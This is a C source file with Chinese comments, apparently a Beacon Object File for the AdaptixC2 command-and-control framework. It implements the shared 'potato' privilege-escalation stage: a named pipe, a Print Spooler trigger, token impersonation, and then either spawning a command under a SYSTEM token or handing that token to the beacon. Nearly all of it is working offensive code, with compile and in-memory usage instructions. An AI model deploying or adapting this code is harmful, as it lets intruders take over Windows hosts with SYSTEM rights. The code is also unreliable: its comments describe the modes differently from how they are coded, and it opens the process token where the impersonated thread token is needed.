// ============================================================================
//  potato_tail.c — 土豆家族（GodPotato/SweetPotato/JuicyPotato/PrintSpoofer…）
//  的「公共尾段」BOF 化骨架，用于 AdaptixC2 beacon 的 `execute bof`（纯内存）
// ============================================================================
//  为什么要这么拆：
//    所有土豆变体的差别只有「触发端」(trigger) —— 让某个高权限服务去连你的
//    命名管道。触发之后的部分是同一个：ImpersonateNamedPipeClient →
//    DuplicateTokenEx(SecurityImpersonation→TokenPrimary) →
//    CreateProcessWithTokenW / BeaconUseToken。
//    所以维护 1 份尾段 + N 个 trigger 函数，而不是 N 个 exe。
//
//  参数（由 axs 用 ax.bof_pack 打包，与 Extension-Kit 的 DCOMPotato 同格式）：
//    int    mode     0=自检(同用户)  1=spooler 触发  2=只做尾段(由外部触发)
//    wstr   cmd      触发成功后要执行的命令行（mode=0 时可空）
//
//  编译（产出 COFF，不是 PE，目标机零落地）：
//    x86_64-w64-mingw32-gcc -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x64.o potato_tail.c
//    i686-w64-mingw32-gcc   -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x86.o potato_tail.c
//
//  用法（axs）：execute bof "<...>/potato_tail.x64.o" <bof_pack 结果>
// ============================================================================

#include <windows.h>
#include <winspool.h>

// ---- 最小 beacon.h（符号名由 COFF 加载器按 __imp_ 前缀 + djb2 哈希解析）----
typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT int   BeaconDataInt(datap* parser);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);
DECLSPEC_IMPORT BOOL  BeaconIsAdmin();
DECLSPEC_IMPORT BOOL  BeaconUseToken(HANDLE token);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

// ---- 动态解析的 Win32（BOF 惯例：DLL$Func，加载器用 LoadLibraryA + 哈希找符号）----
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateNamedPipeA(LPCSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ConnectNamedPipe(HANDLE, LPOVERLAPPED);
/* ImpersonateNamedPipeClient / RevertToSelf 在 kernel32 里是**转发导出**（-> kernelbase），
   本项目 bof_loader 的 GetSymbolAddress 转发路径解析不出来（会报 BOF_ERROR_SYMBOL）。
   直接引用 KERNELBASE 的非转发导出，走普通 `$ 解析即可。 */
DECLSPEC_IMPORT BOOL   WINAPI KERNELBASE$ImpersonateNamedPipeClient(HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNELBASE$RevertToSelf(void);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetCurrentProcessId(void);
DECLSPEC_IMPORT void   WINAPI KERNEL32$Sleep(DWORD);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$DuplicateTokenEx(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$GetTokenInformation(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$LookupPrivilegeValueA(LPCSTR, LPCSTR, PLUID);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$CreateProcessWithTokenW(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

// spooler 触发（PrintSpoofer 路线）：让 spoolsv 主动连我们的管道
/* winspool.drv 模块名带扩展名，无法写成 C 标识符：运行时用 LoadLibraryA + GetProcAddress 解析 */

// ---------------------------------------------------------------------------
//  尾段：拿到 impersonation token 之后提权
// ---------------------------------------------------------------------------
static HANDLE g_pipe = INVALID_HANDLE_VALUE;
static char   g_pipeName[MAX_PATH];
static wchar_t g_pipeNameW[MAX_PATH];

static BOOL BuildPipeName(void)
{
    DWORD pid = KERNEL32$GetCurrentProcessId();
    const char* hex = "0123456789abcdef";
    const char* pre = "\\\\.\\pipe\\";
    char* out = g_pipeName;
    unsigned int v[2];
    v[0] = pid;
    v[1] = (unsigned int)(ULONG_PTR)&g_pipe;

    while (*pre) *out++ = *pre++;
    for (int n = 0; n < 2; n++) {
        for (int s = 28; s >= 0; s -= 4)
            *out++ = hex[(v[n] >> s) & 0xF];
    }
    *out = 0;
    // 宽字符版本（spooler 触发必须是 UNICODE 路径）
    int i = 0;
    for (; g_pipeName[i] && i < MAX_PATH - 1; i++)
        g_pipeNameW[i] = (wchar_t)g_pipeName[i];
    g_pipeNameW[i] = 0;
    return TRUE;
}

// 触发端：把高权限连接送到管道上。返回 TRUE 表示已有人连上来。
static BOOL TriggerSeImpersonate(int mode)
{
    if (mode == 0) {
        // 自检：本进程用当前身份连一次，只为验证 尾段 逻辑跑得通
        HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                        OPEN_EXISTING, 0, NULL);
        if (h == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_ERROR, "selftest: client connect failed (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        KERNEL32$CloseHandle(h);
        return TRUE;
    }

    if (mode == 1) {
        // PrintSpoofer 路线：spoolsv 会以 SYSTEM 连回来（要求 Spooler 服务在跑）
        HMODULE hSpool = KERNEL32$LoadLibraryA("winspool.drv");
        if (!hSpool) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: winspool.drv load failed\n");
            return FALSE;
        }
        typedef BOOL (WINAPI *pOpenPrinterA)(LPSTR, LPHANDLE, LPPRINTER_DEFAULTSA);
        typedef DWORD (WINAPI *pRpcRemote)(HANDLE, DWORD, DWORD, LPWSTR, DWORD, LPWSTR);
        pOpenPrinterA pOpen = (pOpenPrinterA)KERNEL32$GetProcAddress(hSpool, "OpenPrinterA");
        pRpcRemote   pRpc  = (pRpcRemote)KERNEL32$GetProcAddress(hSpool, "RpcRemoteFindFirstPrinterChangeNotificationEx");
        if (!pOpen || !pRpc) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: exports not found\n");
            return FALSE;
        }
        HANDLE hPrinter = NULL;
        if (!pOpen("\\\\127.0.0.1", &hPrinter, NULL) || hPrinter == NULL) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: OpenPrinter failed, service down? (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        pRpc(hPrinter, 0 /*PRINTER_CHANGE_ADD_JOB*/, 0, g_pipeNameW, 0, NULL);
        KERNEL32$CloseHandle(hPrinter);
        return TRUE;   // 是否真的连上来，由 ConnectNamedPipe 的结果决定
    }

    if (mode == 2) {
        // 逐变体移植位：DCOM / RpcSs / EFS-RPC / WinRM 等触发代码写在这个分支。
        // 返回 TRUE 表示"触发已发出"，是否真的连上由后面的 ConnectNamedPipe 判定。
        BeaconPrintf(CALLBACK_ERROR,
                     "mode 2: port the variant trigger here (see bof/triggers/README.md)\n");
        return FALSE;
    }

    if (mode == 3) {
        // 外部触发：管道已建好，直接等对端连入。
        // 用法：先跑本 BOF（异步 -a），再用另一个 trigger BOF / 进程去连 g_pipeName。
        BeaconPrintf(CALLBACK_OUTPUT, "mode 3: waiting for external trigger on %s\n", g_pipeName);
        return TRUE;
    }

    BeaconPrintf(CALLBACK_ERROR, "unknown mode %d\n", mode);
    return FALSE;
}

static DWORD WINAPI SelfTestThread(LPVOID param)
{
    KERNEL32$Sleep(150);
    HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                    OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        KERNEL32$CloseHandle(h);
    }
    return 0;
}

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int   mode = BeaconDataInt(&parser);
    int   cmdLen = 0;
    char* cmdW = BeaconDataExtract(&parser, &cmdLen);   // UTF-16 命令行
    wchar_t* cmd = (wchar_t*)cmdW;

    BeaconPrintf(CALLBACK_OUTPUT, "potato_tail: mode=%d admin=%d\n", mode, BeaconIsAdmin());

    BuildPipeName();
    BeaconPrintf(CALLBACK_OUTPUT, "pipe: %s\n", g_pipeName);

    g_pipe = KERNEL32$CreateNamedPipeA(
        g_pipeName,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_BYTE | PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS,
        1, 0x1000, 0x1000, 0, NULL);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "CreateNamedPipeA failed (%lu)\n", KERNEL32$GetLastError());
        return;
    }

    HANDLE hSelfThread = NULL;
    if (mode == 0)
        hSelfThread = KERNEL32$CreateThread(NULL, 0, SelfTestThread, NULL, 0, NULL);
    else if (!TriggerSeImpersonate(mode)) {
        BeaconPrintf(CALLBACK_ERROR, "trigger failed\n");
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    // 等触发端连上来（ERROR_PIPE_CONNECTED=535 / ERROR_NO_DATA=232 都算已连上）
    if (!KERNEL32$ConnectNamedPipe(g_pipe, NULL)) {
        DWORD e = KERNEL32$GetLastError();
        if (e != ERROR_PIPE_CONNECTED && e != ERROR_NO_DATA) {
            BeaconPrintf(CALLBACK_ERROR, "ConnectNamedPipe failed (%lu)\n", e);
            KERNEL32$CloseHandle(g_pipe);
            return;
        }
    }

    if (!KERNELBASE$ImpersonateNamedPipeClient(g_pipe)) {
        BeaconPrintf(CALLBACK_ERROR, "ImpersonateNamedPipeClient failed (%lu)\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    // 当前线程现在带着 pipe 客户端的身份（理想情况下是 SYSTEM）
    HANDLE hImp = NULL, hPrim = NULL;
    BOOL ok = FALSE;

    if (ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(), TOKEN_DUPLICATE | TOKEN_QUERY, &hImp)) {
        if (ADVAPI32$DuplicateTokenEx(hImp, MAXIMUM_ALLOWED, NULL,
                                      SecurityImpersonation, TokenPrimary, &hPrim)) {
            if (cmd && cmd[0]) {
                STARTUPINFOW si = { 0 };
                PROCESS_INFORMATION pi = { 0 };
                si.cb = sizeof(si);
                ok = ADVAPI32$CreateProcessWithTokenW(hPrim, 0 /*LOGON_WITH_PROFILE*/,
                                                      NULL, cmd, 0, NULL, NULL, &si, &pi);
                if (ok) {
                    BeaconPrintf(CALLBACK_OUTPUT, "spawned pid=%lu under impersonated token\n", pi.dwProcessId);
                    KERNEL32$CloseHandle(pi.hProcess);
                    KERNEL32$CloseHandle(pi.hThread);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, "CreateProcessWithTokenW failed (%lu)\n", KERNEL32$GetLastError());
                }
            } else {
                // 不落地执行：直接把 SYSTEM 令牌塞给 beacon 会话
                ok = BeaconUseToken(hPrim);
                BeaconPrintf(ok ? CALLBACK_OUTPUT : CALLBACK_ERROR,
                             "BeaconUseToken -> %s\n", ok ? "SYSTEM (check whoami /priv)" : "failed");
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "DuplicateTokenEx failed (%lu)\n", KERNEL32$GetLastError());
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "OpenProcessToken failed (%lu)\n", KERNEL32$GetLastError());
    }

    KERNELBASE$RevertToSelf();
    if (hImp)  KERNEL32$CloseHandle(hImp);
    if (hPrim) KERNEL32$CloseHandle(hPrim);
    KERNEL32$CloseHandle(g_pipe);
}
